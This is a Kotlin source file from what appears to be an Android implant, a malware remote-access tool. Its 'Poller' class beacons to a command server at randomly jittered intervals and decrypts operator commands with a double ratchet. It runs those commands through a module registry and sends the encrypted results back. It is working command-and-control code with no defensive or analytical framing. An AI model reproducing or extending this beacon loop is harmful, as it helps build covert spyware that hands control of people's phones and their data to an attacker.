package com.platform.client.net

import android.content.Context
import android.util.Log
import com.platform.client.core.*
import com.platform.client.modules.ModuleRegistry
import kotlinx.serialization.json.*
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.math.max
import kotlin.random.Random

class Poller(
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    private val http: HttpClient,
    private val ratchet: DoubleRatchet?,
    private val registry: ModuleRegistry,
    private val ctx: Context? = null,
) {
    private val running = AtomicBoolean(false)
    @Volatile var beaconInterval: Int = cfg.beaconMin
    private val json = Json { ignoreUnknownKeys = true }

    fun start() {
        if (!running.compareAndSet(false, true)) return
        Thread { loop() }.apply { isDaemon = true; name = "poller" }.start()
    }

    fun stop() = running.set(false)

    private fun loop() {
        while (running.get()) {
            try {
                val data = poll()
                if (data != null) handle(data)
            } catch (t: Throwable) {
                Log.w("poller", "cycle failed: ${t.message}")
            }

            val base = max(1, beaconInterval)
            val jitter = (base * cfg.jitterPct).toInt().coerceIn(0, base - 1)
            val sleep = Random.nextInt(base - jitter, base + jitter + 1)

            try { Thread.sleep(sleep * 1000L) } catch (_: InterruptedException) { return }
        }
    }

    private fun poll(): JsonObject? {
        val resp = http.get("poll")
        if (!resp.isSuccessful) return null
        val body = resp.body?.string() ?: return null
        return json.parseToJsonElement(body).jsonObject
    }

    private fun handle(data: JsonObject) {
        val cmdEl = data["cmd"] ?: return
        if (cmdEl is JsonNull) return
        val cmdToken = cmdEl.jsonPrimitive.contentOrNull ?: return
        val deliveryId = data["delivery_id"]?.jsonPrimitive?.content ?: return
        val commandId = data["command_id"]?.jsonPrimitive?.content ?: return
        val ratchetSeq = data["ratchet_seq"]?.jsonPrimitive?.intOrNull ?: 0
        data["beacon_interval"]?.jsonPrimitive?.intOrNull?.let { beaconInterval = it }

        val plaintext = decryptCommand(cmdToken, deliveryId, commandId) ?: return
        persistRatchet()

        val result = try {
            kotlinx.coroutines.runBlocking { registry.dispatch(plaintext) }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error"); put("error", t.message ?: "unknown")
            }.toString()
        }

        val resultToken = encryptResult(result, deliveryId, commandId)
        persistRatchet()
        ack(deliveryId, commandId, ratchetSeq, resultToken)
    }

    private fun decryptCommand(token: String, deliveryId: String, commandId: String): String? {
        val aad = "${cfg.deviceId}|cmd|$deliveryId:$commandId".toByteArray()
        val pt = ratchet?.decrypt(token, aad) ?: return null
        return pt.decodeToString()
    }

    private fun encryptResult(result: String, deliveryId: String, commandId: String): String {
        val aad = "${cfg.deviceId}|ack|$deliveryId:$commandId".toByteArray()
        return ratchet?.encrypt(result.toByteArray(), aad) ?: result
    }

    private fun persistRatchet() {
        val r = ratchet ?: return
        val c = ctx ?: return
        try { RatchetStore.save(c, r) } catch (_: Throwable) {}
    }

    private fun ack(deliveryId: String, commandId: String, ratchetSeq: Int, result: String) {
        val payload = buildJsonObject {
            put("delivery_id", deliveryId)
            put("command_id", commandId)
            put("result_status", "ok")
            put("result", result)
            put("ratchet_seq", ratchetSeq)
        }.toString().toByteArray()
        try {
            http.post("ack", payload).close()
        } catch (_: Throwable) {}
    }
}
